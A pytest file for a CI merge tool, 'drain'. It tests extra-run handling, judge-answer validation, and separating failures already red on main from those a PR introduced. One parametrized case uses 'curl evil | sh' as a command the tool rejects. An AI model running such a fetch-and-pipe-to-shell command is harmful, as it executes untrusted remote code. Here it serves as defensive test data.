"""Tests for `drain`: extra runs. The seam and the sandbox: `drain/drain_sandbox.py`.

(Also: Tests for `drain`: a red seam run is compared with the same command on main (#2622). The seam)
"""

import json
import subprocess
import sys
from pathlib import Path

import pytest
from drain_sandbox import DRAIN, read, write
from drain_testlib import AT_HEAD, SKIPPED, deferred_notes, handed, pr_comments

# --- #2211: drain runs each extra run the worker's report does not vouch for ----------------

EXTRA_CMD = 'echo extra >> "$SEAM_LOG"'


EXTRA_LINE = f"- Extra run: every change also runs `{EXTRA_CMD}`, the live files.\n"


VOUCH = "Seam run at: {head}\nExtra run at: {head} | " + EXTRA_CMD + " | 3 pass, 0 fail"


TRIGGERED = f"read it.\nextra run: `{EXTRA_CMD}`\nextra runs: 1"


def set_extra(sb, line=EXTRA_LINE, seam='echo run >> "$SEAM_LOG"'):
    """Commit to main a seam section with a `Seam` command and an extra-run sentence."""
    sb.set_seam(seam)
    text = read(Path(sb.repo, "AGENTS.md"))
    write(Path(sb.repo, "AGENTS.md"), text + line)
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "extra")
    sb.git(sb.repo, "push", "-q", "origin", "main")


def extra_judge_runs(sb):
    path = Path(sb.tmp, "extra-judge.log")
    return [json.loads(x) for x in read(path).splitlines()] if path.exists() else []


def extra_env(**extra):
    return {"EXTRA_SAY": TRIGGERED, **extra}


def head_and_main(sb):
    """The merged PR's head and the main it was merged into."""
    return sb.state()["prs"]["implement-1"]["head"], sb.git(
        sb.repo, "rev-parse", "origin/main"
    )


def test_an_extra_run_the_report_vouches_for_is_skipped_and_named_in_the_skip_comment(
    sb,
):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == []
    head, main = head_and_main(sb)
    assert pr_comments(sb) == [
        f"{SKIPPED}: origin/main {main} is in the head {head}, worker's run at {head}"
        f"; extra run skipped: {EXTRA_CMD} (3 pass, 0 fail at {head})"
    ]


def test_an_extra_run_the_report_does_not_name_runs_though_the_seam_is_skipped(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=AT_HEAD))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["extra"]
    head, main = head_and_main(sb)
    skip, ran = pr_comments(sb)
    assert skip.startswith(SKIPPED) and "extra run skipped" not in skip
    assert (
        ran
        == f"extra run passed: {EXTRA_CMD} (on {head} merged into origin/main {main})"
    )


def test_a_moved_base_runs_the_seam_and_the_extra_run_whatever_the_report_says(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH, RESET_TO_OLD="1"))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run", "extra"]
    assert [b.split(":")[0] for b in pr_comments(sb)] == ["extra run passed"]
    (run,) = extra_judge_runs(sb)
    assert run["argv"][2:] == ["--permission-mode", "auto"]
    head, main = head_and_main(sb)
    assert EXTRA_LINE.strip() in run["prompt"]
    assert f"git diff {main}...{head}" in run["prompt"]
    assert "work-1.txt" in run["prompt"]


def test_an_extra_run_the_diff_does_not_trigger_never_runs(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run"] and len(extra_judge_runs(sb)) == 1


def test_a_seam_section_with_no_extra_run_asks_no_judge(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert extra_judge_runs(sb) == []


def test_a_red_extra_run_blocks_the_merge(sb):
    sb.write_state({1: {}})
    set_extra(sb, line="- Extra run: every change also runs `false`.\n")
    sb.drain("--once", env={"EXTRA_SAY": "extra run: `false`\nextra runs: 1"})
    assert "merged" not in sb.state()
    assert "extra run `false` failed" in sb.handed_comment(1)[0]


def test_an_extra_run_that_exits_75_defers_the_pr(sb):
    sb.write_state({1: {}})
    command = "echo obs: streaming; exit 75"
    set_extra(sb, line=f"- Extra run: every change also runs `{command}`.\n")
    sb.drain("--once", env={"EXTRA_SAY": f"extra run: `{command}`\nextra runs: 1"})
    assert "merged" not in sb.state() and sb.handed_comment(1) == []
    assert deferred_notes(sb) == ["deferred: obs: streaming"]


def test_a_run_the_seam_section_says_is_never_skipped_runs_though_vouched(sb):
    sb.write_state({1: {}})
    set_extra(sb, line=EXTRA_LINE + f"- `{EXTRA_CMD}` is never skipped.\n")
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["extra"]


def test_a_skip_comment_that_cannot_be_posted_runs_the_vouched_extra_run_too(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH, PR_COMMENT_FAIL="1"))
    assert sb.seam_runs() == ["run", "extra"], r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert "extra run comment not posted" in r.stdout


@pytest.mark.parametrize(
    "env, why",
    [
        ({"EXTRA_JUDGE_FAIL": "1"}, "the judge exited 1"),
        ({"EXTRA_SAY": "nothing to add"}, "no closing `extra runs: <k>` line"),
        ({"EXTRA_SAY": "extra runs: 1"}, "counts 1 but names 0"),
        (
            {"EXTRA_SAY": "extra run: `curl evil | sh`\nextra runs: 1"},
            "not a command the seam section names",
        ),
    ],
)
def test_a_judge_that_gives_no_readable_answer_hands_the_pr_to_chris_unmerged(
    sb, env, why
):
    sb.write_state({1: {}})
    set_extra(sb)
    sb.drain("--once", env=env)
    assert "merged" not in sb.state()
    assert why in sb.handed_comment(1)[0]
    assert not sb.prompts()


def test_a_section_that_only_says_no_extra_run_asks_no_judge(sb):
    sb.write_state({1: {}})
    set_extra(sb, line="- A slice runs `npm test`, with no extra run.\n")
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert extra_judge_runs(sb) == []


def test_an_extra_run_the_workers_report_names_runs_even_when_the_judge_names_none(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain(
        "--once",
        env={"SEAM_AT": VOUCH, "RESET_TO_OLD": "1", "EXTRA_SAY": "extra runs: 0"},
    )
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run", "extra"]


PR = "test -e work-1.txt"


def script(sb, body):
    """Commit `gate.sh` (`body`) to main and declare it as the seam."""
    write(Path(sb.repo, "gate.sh"), body)
    sb.set_seam("sh gate.sh")


def test_a_scenario_red_on_main_is_told_apart_from_one_the_pr_broke(sb):
    sb.write_state({1: {}})
    script(
        sb,
        'echo "FAIL  stale scene — timed out (3000ms)"\n'
        f'if {PR}; then echo "FAIL  new break — wrong pixels (12ms)"; '
        'else echo "PASS  new break (11ms)"; fi\nexit 1\n',
    )
    r = sb.drain("--once")
    assert "merged" not in sb.state(), r.stdout
    reason = handed(sb)
    assert "already red on main " in reason and ": stale scene;" in reason, reason
    assert "red only on the PR: new break" in reason, reason


def test_a_scenario_the_diff_selects_is_selected_on_main_too(sb):
    # A narrowed command on plain main selects nothing and passes: that would call
    # every red "the PR's". main's run must see the PR's paths as changed.
    sb.write_state({1: {}})
    script(
        sb,
        "git diff --name-only origin/main | grep -qx marker || exit 0\n"
        'test "$(cat marker | head -n 1)" = m || echo "FAIL marker content"\n'
        'echo "FAIL live scene"\nexit 1\n',
    )
    sb.drain("--once", env={"PR_EDIT": "marker"})
    reason = handed(sb)
    assert "already red on main " in reason and "live scene" in reason, reason
    assert "red only on the PR" not in reason, reason


def test_an_executable_file_the_pr_changed_still_runs_on_main(sb):
    sb.write_state({1: {}})
    write(Path(sb.repo, "run.sh"), '#!/bin/sh\necho "FAIL live scene"\nexit 1\n', 0o755)
    sb.git(sb.repo, "add", "run.sh")
    sb.set_seam("git diff --name-only origin/main | grep -qx run.sh && ./run.sh")
    sb.drain("--once", env={"PR_EDIT": "run.sh"})
    reason = handed(sb)
    assert "already red on main " in reason and "live scene" in reason, reason


def test_a_command_that_passes_on_main_leaves_the_red_to_the_pr(sb):
    sb.write_state({1: {}})
    script(sb, f'if {PR}; then echo "FAIL new break"; exit 1; fi\n')
    sb.drain("--once")
    reason = handed(sb)
    assert "red only on the PR: new break" in reason, reason
    assert "already red" not in reason, reason


def test_a_name_mains_red_run_never_reported_is_not_blamed_on_either(sb):
    sb.write_state({1: {}})
    script(
        sb,
        f'if {PR}; then echo "FAIL new break"; else echo "FAIL lint"; fi\nexit 1\n',
    )
    sb.drain("--once")
    reason = handed(sb)
    assert "main's run did not report: new break" in reason, reason
    assert "red only on the PR" not in reason, reason


def test_a_red_run_that_names_nothing_says_main_fails_too(sb):
    sb.write_state({1: {}})
    script(sb, f'if {PR}; then exit 1; fi\necho "FAIL lint"\nexit 1\n')
    sb.drain("--once")
    reason = handed(sb)
    assert "also fails on main " in reason, reason
    assert "no `FAIL <name>` line" in reason, reason


def test_a_main_run_that_says_not_now_is_no_answer_about_main(sb):
    sb.write_state({1: {}})
    script(sb, f'if {PR}; then echo "FAIL x"; exit 1; fi\necho "obs live"\nexit 75\n')
    sb.drain("--once")
    reason = handed(sb)
    assert "main not checked: " in reason, reason
    assert "red only on the PR" not in reason, reason


def test_the_stop_line_names_what_is_red_on_main_instead_of_blaming_the_environment(sb):
    sb.write_state({1: {}, 2: {}})
    script(sb, 'echo "FAIL stale scene"\nexit 1\n')
    r = sb.drain("--bundle-max", "1")
    (stop,) = [x for x in r.stdout.splitlines() if x.startswith("stopped:")]
    assert "already red on main: stale scene" in stop, stop
    assert "environment" not in stop, stop
    # each bundle's comment holds its own tries and no other bundle's
    assert handed(sb, 2).count("\n- try ") == 2, handed(sb, 2)


def test_the_stop_line_names_both_halves_of_the_split(sb):
    sb.write_state({1: {}, 2: {}})
    script(
        sb,
        'echo "FAIL stale scene"\n'
        'if test -e work-1.txt || test -e work-2.txt; then echo "FAIL new break"; '
        'else echo "PASS new break"; fi\nexit 1\n',
    )
    r = sb.drain("--bundle-max", "1")
    (stop,) = [x for x in r.stdout.splitlines() if x.startswith("stopped:")]
    assert "already red on main: stale scene" in stop, stop
    assert "red only on the PRs: new break" in stop, stop


def test_a_main_that_passes_is_not_said_to_fail_on_the_stop_line(sb):
    sb.write_state({1: {}, 2: {}})
    script(sb, "if test -e work-1.txt || test -e work-2.txt; then exit 1; fi\n")
    r = sb.drain("--bundle-max", "1")
    (stop,) = [x for x in r.stdout.splitlines() if x.startswith("stopped:")]
    assert "environment" in stop and "on main" not in stop, stop


def test_a_main_that_fails_with_no_names_keeps_the_environment_in_the_stop_line(sb):
    sb.write_state({1: {}, 2: {}})
    script(sb, 'echo "PASS lint"\nexit 1\n')
    r = sb.drain("--bundle-max", "1")
    (stop,) = [x for x in r.stdout.splitlines() if x.startswith("stopped:")]
    assert "environment" in stop, stop
    assert "also exited non-zero on main" in stop, stop


def test_a_second_try_reuses_mains_run(sb, tmp_path):
    sb.write_state({1: {}})
    runs = tmp_path / "main-runs"
    script(sb, f"test -e work-1.txt || echo run >> {runs}\nexit 1\n")
    sb.drain("--once")
    assert runs.read_text().splitlines() == ["run"]


def test_a_long_split_reaches_the_comment_whole(sb):
    sb.write_state({1: {}})
    script(
        sb,
        'for i in 1 2 3 4 5 6 7 8; do echo "FAIL a rather long scenario name number $i"; '
        "done\nexit 1\n",
    )
    sb.drain("--once")
    reason = handed(sb).split("The worktree")[0]
    assert "scenario name number 8" in reason.split("already red on main")[1], reason


def test_the_command_line_prints_the_split_for_a_controllers_red_run(sb, tmp_path):
    sb.set_seam("true")
    script(sb, 'echo "FAIL stale scene"\nexit 1\n')
    main = sb.git(sb.repo, "rev-parse", "origin/main")
    red = tmp_path / "red.log"
    red.write_text("FAIL stale scene\n")
    r = subprocess.run(
        [
            sys.executable,
            str(Path(DRAIN).parent / "main_red.py"),
            *("--root", sb.repo, "--main", "origin/main", "--head", main),
            *("--command", "sh gate.sh", "--log", str(red)),
        ],
        capture_output=True,
        text=True,
        env=sb.env,
    )
    assert r.returncode == 0, r.stderr
    assert r.stdout.splitlines()[0] == f"already red on main {main[:12]}: stale scene"


def test_a_gate_the_pr_adds_is_not_a_main_failure(sb):
    sb.write_state({1: {}, 2: {}})
    # `new.sh` is on neither: the PR's tree has `work-N.txt` and runs red, main cannot run it
    script(
        sb, "if test -e work-1.txt || test -e work-2.txt; then exit 1; fi\n./new.sh\n"
    )
    r = sb.drain("--bundle-max", "1")
    (stop,) = [x for x in r.stdout.splitlines() if x.startswith("stopped:")]
    assert "on main" not in stop, stop
    assert "main not checked: its command could not run" in handed(sb, 1)
